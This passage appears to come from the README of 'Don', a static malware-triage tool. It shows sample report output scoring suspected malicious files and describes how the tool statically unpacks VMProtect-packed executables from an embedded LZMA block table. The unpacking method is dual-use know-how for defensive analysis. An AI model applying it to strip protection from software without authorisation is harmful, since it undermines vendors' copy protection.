{"capability_score":15,"digest_matches":null,"domains":0,"file":"corpus/go64-hello-upx-lzma.exe","imports":4,"ips":0,"md5":"0d4d68e5fd3ccc686a072ca77de02d13","packer
{"capability_score":15,"digest_matches":null,"domains":0,"file":"corpus/go64-hello-upx.exe","imports":4,"ips":0,"md5":"044a74d86b5d4c5f13a76d65d4d5b2ad","packers":["
```

### B: `don t64.exe timeline`

```text
Build story:

  compile timestamp      2022-08-06 06:41:05 UTC (forgeable - packers wipe or fake it)
  Rich header toolchain  unknown/unused build 0 x0, tool id 0x98 build 20115 x1, tool id 0xab build 40219 x33, tool id 0xaa build 40219 x118, tool id 0x9e build 40219 x9,
  manifest               requestedExecutionLevel=asInvoker
  signature              no certificate table - NOT signed (or signature stripped)
```

### B: `don corpus triage`

```text
BATCH TRIAGE of corpus (19 files, highest score first)
file                               type                               verdict
lookalike-locker.exe               Windows PE (x86-64 (AMD64))        rules high (100/100)
a.js                               script / text                      HIGH (heuristic score 90/100)
run.vbs                            script / text                      HIGH (heuristic score 72/100)
r.bat                              batch file                         SUSPICIOUS (heuristic score 45/100)
dl.ps1                             script / text                      SUSPICIOUS (heuristic score 44/100)
go32-hello-upx.exe                 Windows PE (x86 (i386))            rules low (20/100)
go64-hello-upx-lzma.exe            Windows PE (x86-64 (AMD64))        rules low (20/100)
go64-hello-upx.exe                 Windows PE (x86-64 (AMD64))        rules low (20/100)
win64-delphi-like.exe              Windows PE (x86-64 (AMD64))        rules low (10/100)
win64-driver.sys                   Windows PE (x86-64 (AMD64))        rules low (10/100)
win64-guiapp.exe                   Windows PE (x86-64 (AMD64))        rules low (10/100)
win64-inno-like-setup.exe          Windows PE (x86-64 (AMD64))        rules low (10/100)
win64-lib.dll                      Windows PE (x86-64 (AMD64))        rules low (10/100)
win64-nsis-like-setup.exe          Windows PE (x86-64 (AMD64))        rules low (10/100)
go32-hello.exe                     Windows PE (x86 (i386))            rules clean (0/100)
go64-hello.exe                     Windows PE (x86-64 (AMD64))        rules clean (0/100)
hello.go                           script / text                      CLEAN-LOOKING (heuristic score 0/100)
ok.js                              script / text                      CLEAN-LOOKING (heuristic score 0/100)
ok.ps1                             script / text                      CLEAN-LOOKING (heuristic score 0/100)
static analysis only: no file was run.
```


## Appendix C. Static VMProtect unpacking

Some VMProtect builds keep a table in the file that says where the compressed data is and where it belongs in memory. Don looks for that table before it starts the emulator and, when it finds one, rebuilds the image from it without running a single instruction.

How the table is found: the sections that carry no raw data, no raw pointer and are not marked uninitialized form a run of virtual addresses in the file. That run is the signature. The table starts eight bytes before it and holds (Src RVA, Dst RVA) pairs. The first pair is not a block: its Src is the RVA of five bytes of LZMA properties and its Dst is the property size. Every later pair is one compressed block at Src whose output goes to Dst.

What Don does with it: it copies the headers and the section data into a buffer the size of SizeOfImage, rewrites each section header so its raw data points at its own virtual address and its raw size is its virtual size (that is what a memory image looks like, not a file on disk), then decodes every block with raw LZMA1 using those properties and writes the output at its target.

The report's first line always names the path that produced the image, "rebuilt by the static VMProtect unpacker" or the emulator, so the two are never confused. When the section layout matches but a later check fails, the command fails and names the check: properties that are not five bytes, a target past SizeOfImage, a block that overruns the image, or a stream the decoder will not take. It does not fall back to the emulator after a partial decode.

Limits. This handles the layout above and nothing else. The output is a memory image: the original program's sections are back, the VM sections stay, the import directory is whatever the file had, and Don does not repair it. The image is structurally valid and re-parsed, never run.

The technique was ported from a script the user supplied for this feature.

## Licence

Don's source is under the GNU General Public License, version 2 or later. The full text is in [`LICENSE`](LICENSE).
